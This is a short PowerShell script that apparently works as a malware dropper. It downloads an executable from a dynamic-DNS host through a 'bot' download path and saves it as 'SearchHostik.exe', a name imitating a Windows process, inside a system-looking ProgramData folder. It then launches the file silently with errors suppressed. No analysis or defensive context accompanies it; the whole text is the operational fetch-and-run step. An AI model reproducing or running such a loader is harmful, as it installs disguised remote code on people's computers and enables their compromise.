$TargetDir  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache'
$Url        = 'https://root-flow.duckdns.org/api/bot/download/DenFort'
$TargetName = 'SearchHostik.exe'

$DownloadedFile = Invoke-FileDownload -Url $Url -TargetDir $TargetDir -TargetName $TargetName

if ($DownloadedFile -and (Test-Path $DownloadedFile)) {
    try { Start-Process -FilePath $DownloadedFile } catch {}
}

exit